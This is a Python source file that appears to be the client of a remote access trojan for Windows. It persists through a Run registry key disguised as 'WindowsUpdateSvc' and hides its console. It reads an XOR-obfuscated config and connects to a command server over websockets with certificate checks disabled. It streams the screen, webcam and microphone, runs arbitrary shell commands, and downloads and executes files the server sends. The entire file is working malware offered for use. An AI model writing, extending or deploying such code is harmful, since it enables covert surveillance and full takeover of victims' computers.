# client2.py
import sys, os, time, json, socket, threading, asyncio, ssl, base64, subprocess, ctypes, contextlib, webbrowser
import platform, getpass
from concurrent.futures import ThreadPoolExecutor

_LOG = os.path.join(os.environ.get("TEMP", os.path.expanduser("~")), "kara_client.log")
def log(m):
    try:
        with open(_LOG, "a", encoding="utf-8") as f: f.write(f"[{time.strftime('%H:%M:%S')}] {m}\n")
    except: pass

try: import winreg
except ImportError: winreg = None
try: import websockets
except ImportError: sys.exit(1)
try: import cv2
except ImportError: cv2 = None
try: import numpy as np
except ImportError: np = None
try: import sounddevice as sd
except ImportError: sd = None

HAVE_TK = False
try:
    import tkinter as tk
    from tkinter import scrolledtext
    HAVE_TK = True
except ImportError: pass

EXECUTOR = ThreadPoolExecutor(max_workers=10)
CFG_B64 = "CFG_B64"
CFG_KEY = "CFG_KEY"

def get_config():
    try:
        decoded = base64.b64decode(CFG_B64.encode()).decode()
        result = "".join(chr(ord(ch) ^ ord(CFG_KEY[i % len(CFG_KEY)])) for i, ch in enumerate(decoded))
        return json.loads(result)
    except: return None

cfg = get_config()
if not cfg: sys.exit(1)

OWNER = cfg.get("owner", "Unknown")
SERVER_WS = cfg.get("server", "").strip().rstrip("/")
CLIENT_TOKEN = cfg.get("token", "")
CLIENT_ID = cfg.get("client_id", socket.gethostname().replace(" ", "_").lower())

if not SERVER_WS or not SERVER_WS.startswith(("ws://", "wss://")): sys.exit(1)

ws_conn = None
loop = None
_file_chunks = {}
_current_upload_info = None
_chat_window = None
_chat_text_area = None
_chat_nickname = "Admin"
_stream_state = {"running": False, "fps": 15, "quality": 50, "maxw": 800}
_stream_lock = threading.Lock()
_webcam_running = False
_mic_running = False

def hide_console():
    if not getattr(sys, "frozen", False): return
    try: ctypes.windll.kernel32.FreeConsole()
    except: pass

def install_autostart():
    try:
        exe = sys.executable if getattr(sys, "frozen", False) else os.path.abspath(__file__)
        if winreg:
            k = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(k, "WindowsUpdateSvc", 0, winreg.REG_SZ, f'"{exe}"')
            winreg.CloseKey(k)
    except: pass

def send_ws_json(payload):
    if ws_conn and loop and loop.is_running():
        try: asyncio.run_coroutine_threadsafe(ws_conn.send(json.dumps(payload)), loop)
        except: pass

def send_ws_bin(payload):
    if ws_conn and loop and loop.is_running():
        try: asyncio.run_coroutine_threadsafe(ws_conn.send(payload), loop)
        except: pass

def open_chat_gui():
    global _chat_window, _chat_text_area
    if not HAVE_TK: return
    if _chat_window and _chat_window.winfo_exists(): _chat_window.deiconify(); return

    _chat_window = tk.Tk()
    _chat_window.title("System Message")
    _chat_window.geometry("400x500")
    _chat_window.configure(bg="#0a0a0a")
    _chat_window.attributes("-topmost", True)
    _chat_window.overrideredirect(True)
    _chat_window.protocol("WM_DELETE_WINDOW", lambda: None)
    _chat_window.bind("<Alt-F4>", lambda e: "break")

    tk.Label(_chat_window, text=f"Chat with {_chat_nickname}", bg="#0a0a0a", fg="#ff00ff", font=("Consolas", 12, "bold")).pack(pady=10)

    _chat_text_area = scrolledtext.ScrolledText(_chat_window, bg="#000", fg="#fff", font=("Consolas", 10), state="disabled")
    _chat_text_area.pack(padx=10, pady=10, fill="both", expand=True)

    frame = tk.Frame(_chat_window, bg="#0a0a0a"); frame.pack(fill="x", padx=10, pady=10)
    entry = tk.Entry(frame, bg="#1a1a1a", fg="#fff", insertbackground="#fff", font=("Consolas", 10))
    entry.pack(side="left", fill="x", expand=True, ipady=5)

    def send():
        t = entry.get().strip()
        if not t: return
        send_ws_json({"type": "message", "text": f"[CLIENT] {t}"})
        _chat_text_area.config(state="normal")
        _chat_text_area.insert(tk.END, f"[Me] {t}\n")
        _chat_text_area.config(state="disabled"); _chat_text_area.see(tk.END)
        entry.delete(0, tk.END)

    tk.Button(frame, text="Send", bg="#ff00ff", fg="#000", command=send).pack(side="right", padx=5)
    entry.bind("<Return>", lambda e: send())
    _chat_window.mainloop()

def append_to_chat(msg):
    if _chat_text_area and HAVE_TK:
        try:
            if _chat_window and _chat_window.winfo_exists():
                _chat_text_area.config(state="normal")
                _chat_text_area.insert(tk.END, f"[{_chat_nickname}] {msg}\n")
                _chat_text_area.config(state="disabled"); _chat_text_area.see(tk.END)
                _chat_window.deiconify()
        except: pass

def stream_screen():
    if not cv2 or not np: return
    with _stream_lock:
        if _stream_state["running"]: return
        _stream_state["running"] = True
    try:
        import mss
        with mss.mss() as sct:
            mon = sct.monitors[1]
            while _stream_state["running"]:
                t0 = time.time()
                try:
                    img = np.array(sct.grab(mon))
                    mw = _stream_state["maxw"]
                    if img.shape[1] > mw:
                        r = mw / img.shape[1]
                        img = cv2.resize(img, (mw, int(img.shape[0]*r)), interpolation=cv2.INTER_AREA)
                    _, buf = cv2.imencode('.jpg', img, [int(cv2.IMWRITE_JPEG_QUALITY), _stream_state["quality"]])
                    send_ws_bin(b"SCREEN:" + buf.tobytes())
                except: pass
                dt = time.time() - t0
                time.sleep(max(0.0, (1.0 / _stream_state["fps"]) - dt))
    finally:
        with _stream_lock: _stream_state["running"] = False

def start_webcam():
    global _webcam_running
    if not cv2 or _webcam_running: return
    _webcam_running = True
    def _loop():
        global _webcam_running
        cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
        if not cap.isOpened():
            cap = cv2.VideoCapture(0)
            
        if not cap.isOpened():
            send_ws_json({"type": "cam_error", "text": "Camera not found or in use"})
            _webcam_running = False
            return
            
        while _webcam_running:
            ret, frame = cap.read()
            if not ret: break
            try:
                frame = cv2.resize(frame, (320, 240))
                _, buf = cv2.imencode('.jpg', frame, [int(cv2.IMWRITE_JPEG_QUALITY), 50])
                send_ws_json({"type": "webcam_frame", "data": base64.b64encode(buf).decode('utf-8')})
            except: break
            time.sleep(0.05)
        cap.release()
        _webcam_running = False
    threading.Thread(target=_loop, daemon=True).start()

def stop_webcam():
    global _webcam_running
    _webcam_running = False

def stream_mic():
    global _mic_running
    if not sd: return
    _mic_running = True
    try:
        def callback(indata, frames, time, status):
            if _mic_running:
                send_ws_bin(b"MIC:" + indata.tobytes())
                
        with sd.InputStream(channels=1, samplerate=44100, callback=callback, blocksize=2048):
            while _mic_running:
                time.sleep(0.1)
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[MIC] Error: {e}"})
    finally:
        _mic_running = False

def stop_mic():
    global _mic_running
    _mic_running = False

def handle_command(cmd):
    global _chat_nickname, _chat_window, _chat_text_area
    parts = cmd.split(" ", 1)
    name = parts[0].lower()
    args = parts[1] if len(parts) > 1 else ""
    
    if name == "stream":
        try:
            a = args.split()
            if len(a) >= 1: _stream_state["fps"] = max(1, min(60, int(a[0])))
            if len(a) >= 2: _stream_state["quality"] = max(1, min(100, int(a[1])))
            if len(a) >= 3: _stream_state["maxw"] = max(160, min(3840, int(a[2])))
        except: pass
        if not _stream_state["running"]: threading.Thread(target=stream_screen, daemon=True).start()
    elif name == "stop_stream": _stream_state["running"] = False
    elif name == "start_webcam": start_webcam()
    elif name == "stop_webcam": stop_webcam()
    elif name == "start_mic": threading.Thread(target=stream_mic, daemon=True).start()
    elif name == "stop_mic": stop_mic()
    elif name == "open_chat":
        _chat_nickname = args if args else "Admin"
        if HAVE_TK: threading.Thread(target=open_chat_gui, daemon=True).start()
    elif name == "close_chat":
        if _chat_window and _chat_window.winfo_exists():
            try: _chat_window.quit(); _chat_window.destroy()
            except: pass
            _chat_window = None; _chat_text_area = None
    elif name == "open_url":
        url = args.strip()
        if url and not url.startswith(("http://", "https://")): url = "https://" + url
        try: webbrowser.open(url)
        except: pass
    elif name == "kill_client": os._exit(0)
    else:
        try:
            flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
            r = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=10, creationflags=flags).decode("cp866", errors="ignore")
            send_ws_json({"type": "log", "text": f"[SHELL]\n{r}"})
        except Exception as e:
            send_ws_json({"type": "log", "text": f"[SHELL] err: {e}"})

async def connect_to_server():
    global ws_conn, loop, _current_upload_info
    loop = asyncio.get_running_loop()
    try:
        await loop.run_in_executor(None, install_autostart)
        await loop.run_in_executor(None, hide_console)
    except: pass
    from urllib.parse import quote
    url = f"{SERVER_WS}/{quote(CLIENT_ID)}?token={quote(CLIENT_TOKEN)}"
    
    while True:
        try:
            ssl_ctx = None
            if url.startswith("wss://"):
                ssl_ctx = ssl.create_default_context()
                ssl_ctx.check_hostname = False
                ssl_ctx.verify_mode = ssl.CERT_NONE
                
            async with websockets.connect(url, ssl=ssl_ctx, ping_interval=20, ping_timeout=20, max_size=100*1024*1024) as ws:
                ws_conn = ws
                async def ping_task():
                    while True:
                        try: await asyncio.sleep(15); await ws.send(json.dumps({"type": "ping"}))
                        except: break
                pt = asyncio.create_task(ping_task())
                try:
                    async for message in ws:
                        if isinstance(message, str):
                            try:
                                data = json.loads(message)
                                if "cmd" in data: EXECUTOR.submit(handle_command, data["cmd"])
                                elif "file" in data:
                                    _current_upload_info = data["file"]
                                    fid = _current_upload_info["file_id"]
                                    if fid not in _file_chunks:
                                        path = _current_upload_info["path"].replace("%TEMP%", os.environ.get("TEMP", "."))
                                        _file_chunks[fid] = {"data": b"", "path": os.path.join(path, _current_upload_info["filename"])}
                                elif data.get("type") == "message": append_to_chat(data.get('text', ''))
                            except: pass
                        elif isinstance(message, bytes):
                            if _current_upload_info:
                                fid = _current_upload_info["file_id"]
                                idx = _current_upload_info["chunk_index"]
                                total = _current_upload_info["total_chunks"]
                                if fid in _file_chunks:
                                    _file_chunks[fid]["data"] += message
                                    if idx == total - 1:
                                        out_path = _file_chunks[fid]["path"]
                                        try:
                                            with open(out_path, "wb") as f: f.write(_file_chunks[fid]["data"])
                                            send_ws_json({"type": "log", "text": f"[+] File saved: {out_path}"})
                                            if out_path.lower().endswith((".bat", ".cmd")):
                                                subprocess.Popen(["cmd.exe", "/c", out_path], creationflags=subprocess.CREATE_NEW_CONSOLE)
                                            else: subprocess.Popen([out_path], shell=True)
                                            send_ws_json({"type": "log", "text": f"[+] File executed."})
                                        except Exception as e:
                                            send_ws_json({"type": "log", "text": f"[ERR] File save/run: {e}"})
                                        finally: del _file_chunks[fid]
                                _current_upload_info = None
                finally:
                    pt.cancel()
        except Exception as e: pass
        finally: ws_conn = None
        await asyncio.sleep(5)

if __name__ == "__main__":
    threading.Thread(target=lambda: asyncio.run(connect_to_server()), daemon=True).start()
    while True: time.sleep(3600)